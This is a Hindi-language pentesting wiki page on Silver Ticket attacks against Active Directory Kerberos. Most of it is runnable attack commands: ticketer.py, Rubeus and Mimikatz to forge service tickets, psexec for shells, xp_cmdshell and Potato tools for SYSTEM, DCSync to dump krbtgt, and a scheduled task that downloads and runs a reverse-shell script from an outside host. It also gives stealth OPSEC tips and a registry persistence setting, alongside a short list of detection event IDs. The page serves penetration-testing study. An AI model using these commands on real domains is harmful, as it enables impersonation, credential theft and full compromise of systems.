# <span class="translation-source-anchor" id="silver-ticket"></span>सिल्वर टिकट

{{#include ../../banners/hacktricks-training.md}}



## <span class="translation-source-anchor" id="silver-ticket-1"></span>सिल्वर टिकट

**सिल्वर टिकट** हमले में Active Directory (AD) परिवेशों में सर्विस टिकटों का शोषण किया जाता है। यह तरीका **किसी सर्विस खाते का NTLM हैश प्राप्त करने** पर निर्भर करता है—जैसे किसी कंप्यूटर खाते का—ताकि Ticket Granting Service (TGS) टिकट जाली बनाया जा सके। इस जाली टिकट से हमलावर नेटवर्क पर विशिष्ट सेवाओं तक पहुँच सकता है और **किसी भी उपयोगकर्ता का रूप धारण** कर सकता है; आम तौर पर उसका लक्ष्य प्रशासनिक विशेषाधिकार प्राप्त करना होता है। इस बात पर ज़ोर दिया जाता है कि टिकट जाली बनाने के लिए AES कुंजियों का उपयोग अधिक सुरक्षित है और इसका पता लगाना कठिन है।<sup>[[1]](#references)[[2]](#references)</sup>

> [!WARNING]
> सिल्वर टिकट का पता लगाना गोल्डन टिकट की तुलना में कठिन होता है, क्योंकि इसके लिए krbtgt खाते के बजाय केवल **सर्विस खाते का हैश** चाहिए। हालाँकि, इनका उपयोग केवल लक्षित विशिष्ट सेवा तक सीमित होता है। इसके अलावा, केवल किसी उपयोगकर्ता का पासवर्ड चुराना।
इसके अलावा, यदि आप **SPN वाले खाते का पासवर्ड** हासिल कर लेते हैं, तो उस पासवर्ड से किसी भी उपयोगकर्ता का रूप धारण करने वाला सिल्वर टिकट बनाकर उस सेवा तक पहुँच सकते हैं।

### <span class="translation-source-anchor" id="modern-kerberos-changes-aes-only-domains"></span>Kerberos में आधुनिक बदलाव (केवल AES वाले डोमेन)

- **8 नवंबर 2022 (KB5021131)** से शुरू होने वाले Windows अपडेट, संभव होने पर सर्विस टिकटों के लिए डिफ़ॉल्ट रूप से **AES सत्र कुंजियों** का उपयोग करते हैं और धीरे-धीरे RC4 को हटा रहे हैं। उम्मीद है कि DCs में RC4 **2026 के मध्य तक डिफ़ॉल्ट रूप से अक्षम** होगा, इसलिए सिल्वर टिकटों के लिए NTLM/RC4 हैश पर निर्भर रहने से अब अक्सर `KRB_AP_ERR_MODIFIED` त्रुटि आती है। लक्षित सर्विस खाते के लिए हमेशा **AES कुंजियाँ** (`aes256-cts-hmac-sha1-96` / `aes128-cts-hmac-sha1-96`) निकालें।<sup>[[5]](#references)</sup>
- यदि सर्विस खाते का `msDS-SupportedEncryptionTypes` केवल AES तक सीमित है, तो आपको `/aes256` या `-aesKey` से टिकट जाली बनाना होगा; NTLM हैश होने पर भी RC4 (`/rc4` या `-nthash`) काम नहीं करेगा।<sup>[[6]](#references)</sup>
- gMSA/कंप्यूटर खातों के पासवर्ड हर 30 दिन में बदलते हैं; टिकट जाली बनाने से पहले LSASS, Secretsdump/NTDS या DCsync से **मौजूदा AES कुंजी** निकालें।
- OPSEC: टूल में टिकट की डिफ़ॉल्ट अवधि अक्सर **10 वर्ष** होती है; असामान्य अवधि के कारण पता चलने से बचने के लिए वास्तविक अवधि सेट करें (जैसे, `-duration 600` मिनट)।<sup>[[6]](#references)</sup>

टिकट बनाने के लिए, ऑपरेटिंग सिस्टम के आधार पर अलग-अलग टूल इस्तेमाल किए जाते हैं:

### <span class="translation-source-anchor" id="on-linux"></span>Linux पर

```bash
# Forge with AES instead of RC4 (supports gMSA/machine accounts)
python ticketer.py -aesKey <AES256_HEX> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn <SERVICE_PRINCIPAL_NAME> <USER>
# or read key directly from a keytab (useful when only keytab is obtained)
python ticketer.py -keytab service.keytab -spn <SPN> -domain <DOMAIN> -domain-sid <DOMAIN_SID> <USER>

# shorten validity for stealth
python ticketer.py -aesKey <AES256_HEX> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn cifs/<HOST_FQDN> -duration 480 <USER>

export KRB5CCNAME=/root/impacket-examples/<TICKET_NAME>.ccache
python psexec.py <DOMAIN>/<USER>@<TARGET> -k -no-pass
```

### <span class="translation-source-anchor" id="on-windows"></span>Windows पर

```bash
# Using Rubeus to request a service ticket and inject (works when you already have a TGT)
# /ldap option is used to get domain data automatically
rubeus.exe asktgs /user:<USER> [/aes256:<HASH> /aes128:<HASH> /rc4:<HASH>] \
  /domain:<DOMAIN> /ldap /service:cifs/<TARGET_FQDN> /ptt /nowrap /printcmd

# Forging the ticket directly with Mimikatz (silver ticket => /service + /target)
mimikatz.exe "kerberos::golden /domain:<DOMAIN> /sid:<DOMAIN_SID> \
  /aes256:<HASH> /user:<USER> /service:<SERVICE> /target:<TARGET> /ptt"
# RC4 still works only if the DC and service accept RC4
mimikatz.exe "kerberos::golden /domain:<DOMAIN> /sid:<DOMAIN_SID> \
  /rc4:<HASH> /user:<USER> /service:<SERVICE> /target:<TARGET> /ptt"

# Inject an already forged kirbi
mimikatz.exe "kerberos::ptt <TICKET_FILE>"
.\Rubeus.exe ptt /ticket:<TICKET_FILE>

# Obtain a shell
.\PsExec.exe -accepteula \\<TARGET> cmd
```

पीड़ित के फ़ाइल सिस्टम तक पहुँचने के लिए CIFS सेवा को एक सामान्य लक्ष्य बताया गया है, लेकिन HOST और RPCSS जैसी अन्य सेवाओं का भी कार्यों और WMI क्वेरी के लिए शोषण किया जा सकता है।

### <span class="translation-source-anchor" id="example-mssql-service-mssqlsvc--potato-to-system"></span>उदाहरण: MSSQL सेवा (MSSQLSvc) + SYSTEM तक पहुँचने के लिए Potato

यदि आपके पास ऐसे खाते का NTLM हैश (या AES कुंजी) है जिसके पास **पंजीकृत, सटीक SQL सेवा SPN** है, तो हो सकता है कि वह सेवा जाली सर्विस टिकट स्वीकार कर ले। टिकट में सेवा वर्ग और होस्टनेम वास्तविक SPN से मेल खाने चाहिए; यह न मानें कि हर इंस्टॉलेशन में `MSSQLSvc/` ही इस्तेमाल होता है। दावा की गई पहचान को ऐसे SQL लॉगिन से भी जुड़ा होना चाहिए जिसके पास `xp_cmdshell` सक्षम करने और चलाने के लिए आवश्यक अनुमतियाँ हों। सफल `xp_cmdshell` कमांड SQL सेवा प्रक्रिया की पहचान (या गैर-sysadmin कॉल करने वालों के लिए कॉन्फ़िगर किए गए प्रॉक्सी) के अंतर्गत चलते हैं। अलग Potato पथ पर विचार करने से पहले, सक्षम `SeImpersonatePrivilege` के लिए उस **प्रोसेस टोकन** की जाँच करें; केवल सेवा कॉन्फ़िगरेशन या SPN इसका प्रमाण नहीं है।<sup>[[4]](#references)</sup>

```bash
# Forge a silver ticket for MSSQLSvc (AES example)
python ticketer.py -aesKey <SQLSVC_AES256> -domain-sid <DOMAIN_SID> -domain <DOMAIN> \
  -spn MSSQLSvc/<host.fqdn>:1433 administrator
export KRB5CCNAME=$PWD/administrator.ccache

# Connect to SQL using Kerberos and run commands via xp_cmdshell
impacket-mssqlclient -k -no-pass <DOMAIN>/administrator@<host.fqdn>:1433 \
  -q "EXEC sp_configure 'show advanced options',1;RECONFIGURE;EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;EXEC xp_cmdshell 'whoami'"
```

- यदि परिणामी संदर्भ में SeImpersonatePrivilege है (जो अक्सर सेवा खातों के लिए सही होता है), तो SYSTEM पाने के लिए Potato वेरिएंट का उपयोग करें:

```bash
# On the target host (via xp_cmdshell or interactive), run e.g. PrintSpoofer/GodPotato
PrintSpoofer.exe -c "cmd /c whoami"
# or
GodPotato -cmd "cmd /c whoami"
```

MSSQL का दुरुपयोग करने और xp_cmdshell सक्षम करने के बारे में अधिक जानकारी:

{{#ref}}
abusing-ad-mssql.md
{{#endref}}

Potato तकनीकों का अवलोकन:

{{#ref}}
../windows-local-privilege-escalation/roguepotato-and-printspoofer.md
{{#endref}}

## <span class="translation-source-anchor" id="available-services"></span>उपलब्ध सेवाएँ

| सेवा प्रकार                               | सेवा सिल्वर टिकट                                                     |
| ------------------------------------------ | -------------------------------------------------------------------------- |
| WMI                                        | <p>होस्ट</p><p>RPCSS</p>                                                    |
| PowerShell रिमोटिंग                        | <p>HOST</p><p>HTTP</p><p>OS के अनुसार यह भी:</p><p>WSMAN</p><p>RPCSS</p> |
| WinRM                                      | <p>HOST</p><p>HTTP</p><p>कुछ मामलों में आप सीधे यह माँग सकते हैं: WINRM</p> |
| शेड्यूल किए गए कार्य                            | होस्ट                                                                       |
| Windows फ़ाइल शेयर, psexec भी            | CIFS                                                                       |
| LDAP ऑपरेशन, जिसमें DCSync शामिल है           | LDAP                                                                       |
| Windows रिमोट सर्वर एडमिनिस्ट्रेशन टूल्स | <p>RPCSS</p><p>LDAP</p><p>CIFS</p>                                         |
| गोल्डन टिकट                             | krbtgt                                                                     |

**Rubeus** का उपयोग करके, आप पैरामीटर से इन सभी टिकटों के लिए **अनुरोध कर सकते हैं** ]:

- `/altservice:host,RPCSS,http,wsman,cifs,ldap,krbtgt,winrm`

### <span class="translation-source-anchor" id="silver-tickets-event-ids"></span>सिल्वर टिकट इवेंट आईडी

- 4624: खाता लॉगऑन
- 4634: खाता लॉगऑफ़
- 4672: व्यवस्थापक लॉगऑन
- **एक ही क्लाइंट/सेवा के लिए DC पर इससे पहले 4768/4769 न होना** इस बात का आम संकेत है कि फ़र्ज़ी TGS सीधे सेवा को प्रस्तुत किया जा रहा है।
- असामान्य रूप से लंबी टिकट अवधि या अप्रत्याशित एन्क्रिप्शन प्रकार (जब डोमेन AES लागू करता हो, तब RC4) भी 4769/4624 डेटा में ध्यान देने योग्य हैं।

## <span class="translation-source-anchor" id="persistence"></span>स्थायित्व

मशीनों को हर 30 दिनों में अपना पासवर्ड बदलने से रोकने के लिए `HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters\DisablePasswordChange = 1` सेट करें या आप `HKLM\SYSTEM\CurrentControlSet\Services\NetLogon\Parameters\MaximumPasswordAge` सेट कर सकते हैं मशीनों का पासवर्ड कब बदला जाना चाहिए, यह बताने के लिए रोटेशन अवधि को 30 दिनों से अधिक मान पर सेट करें।<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="abusing-service-tickets"></span>सेवा टिकटों का दुरुपयोग

निम्नलिखित उदाहरणों में कल्पना करें कि टिकट व्यवस्थापक खाते का रूप धारण करके प्राप्त किया गया है।

### CIFS

इस टिकट से आप **SMB** के ज़रिए `C$` और `ADMIN$` फ़ोल्डर तक पहुँच सकेंगे (यदि वे उपलब्ध हों) और कुछ इस तरह करके दूरस्थ फ़ाइल सिस्टम के किसी हिस्से में फ़ाइलें कॉपी कर सकेंगे:

```bash
dir \\vulnerable.computer\C$
dir \\vulnerable.computer\ADMIN$
copy afile.txt \\vulnerable.computer\C$\Windows\Temp
```

आप होस्ट के भीतर शेल भी प्राप्त कर सकेंगे या **psexec** का उपयोग करके मनमाने कमांड निष्पादित कर सकेंगे:


{{#ref}}
../lateral-movement/psexec-and-winexec.md
{{#endref}}

### <span class="translation-source-anchor" id="host"></span>होस्ट

इस अनुमति से आप दूरस्थ कंप्यूटरों पर शेड्यूल किए गए टास्क बना सकते हैं और मनमाने कमांड निष्पादित कर सकते हैं:

```bash
#Check you have permissions to use schtasks over a remote server
schtasks /S some.vuln.pc
#Create scheduled task, first for exe execution, second for powershell reverse shell download
schtasks /create /S some.vuln.pc /SC weekly /RU "NT Authority\System" /TN "SomeTaskName" /TR "C:\path\to\executable.exe"
schtasks /create /S some.vuln.pc /SC Weekly /RU "NT Authority\SYSTEM" /TN "SomeTaskName" /TR "powershell.exe -c 'iex (New-Object Net.WebClient).DownloadString(''http://172.16.100.114:8080/pc.ps1''')'"
#Check it was successfully created
schtasks /query /S some.vuln.pc
#Run created schtask now
schtasks /Run /S mcorp-dc.moneycorp.local /TN "SomeTaskName"
```

### <span class="translation-source-anchor" id="host--rpcss"></span>होस्ट + RPCSS

इन टिकटों से आप **पीड़ित सिस्टम पर WMI निष्पादित कर सकते हैं**]:

```bash
#Check you have enough privileges
Invoke-WmiMethod -class win32_operatingsystem -ComputerName remote.computer.local
#Execute code
Invoke-WmiMethod win32_process -ComputerName $Computer -name create -argumentlist "$RunCommand"

#You can also use wmic
wmic remote.computer.local list full /format:list
```

निम्नलिखित पेज पर **wmiexec के बारे में अधिक जानकारी** पाएँ:


{{#ref}}
../lateral-movement/wmiexec.md
{{#endref}}

### <span class="translation-source-anchor" id="host--wsman-winrm"></span>होस्ट + WSMAN (WINRM)

कंप्यूटर पर winrm के ज़रिए पहुँच होने पर आप **उस तक पहुँच सकते हैं** और PowerShell भी प्राप्त कर सकते हैं:

```bash
New-PSSession -Name PSC -ComputerName the.computer.name; Enter-PSSession PSC
```

winrm का उपयोग करके दूरस्थ होस्ट से कनेक्ट करने के **और तरीकों के बारे में जानने** के लिए निम्नलिखित पेज देखें:


{{#ref}}
../lateral-movement/winrm.md
{{#endref}}

> [!WARNING]
> ध्यान दें कि कंप्यूटर तक पहुँचने के लिए दूरस्थ कंप्यूटर पर **winrm सक्रिय और सुनने की स्थिति में होना चाहिए** .

### LDAP

इस विशेषाधिकार से आप **DCSync** का उपयोग करके DC डेटाबेस डंप कर सकते हैं:

```
mimikatz(commandline) # lsadump::dcsync /dc:pcdc.domain.local /domain:domain.local /user:krbtgt
```

**DCSync के बारे में अधिक जानें** निम्नलिखित पृष्ठ पर:


{{#ref}}
dcsync.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Kerberos: सिल्वर टिकट - ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/kerberos-silver-tickets)
- [2] [Kerberos (II): Kerberos पर हमला कैसे करें? - Tarlogic](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [3] [मशीन अकाउंट पासवर्ड प्रक्रिया - Microsoft Tech Community](https://techcommunity.microsoft.com/blog/askds/machine-account-password-process/396027)
- [4] [HTB Sendai – 0xdf: सिल्वर टिकट + Potato पथ](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [5] [KB5021131 Kerberos हार्डनिंग और RC4 की समाप्ति](https://support.microsoft.com/en-us/topic/kb5021131-how-to-manage-the-kerberos-protocol-changes-related-to-cve-2022-37966-fd837ac3-cdec-4e76-a6ec-86e67501407d)
- [6] [Impacket ticketer.py के मौजूदा विकल्प (AES/keytab/अवधि)](https://kb.offsec.nl/tools/framework/impacket/ticketer-py/)

{{#include ../../banners/hacktricks-training.md}}
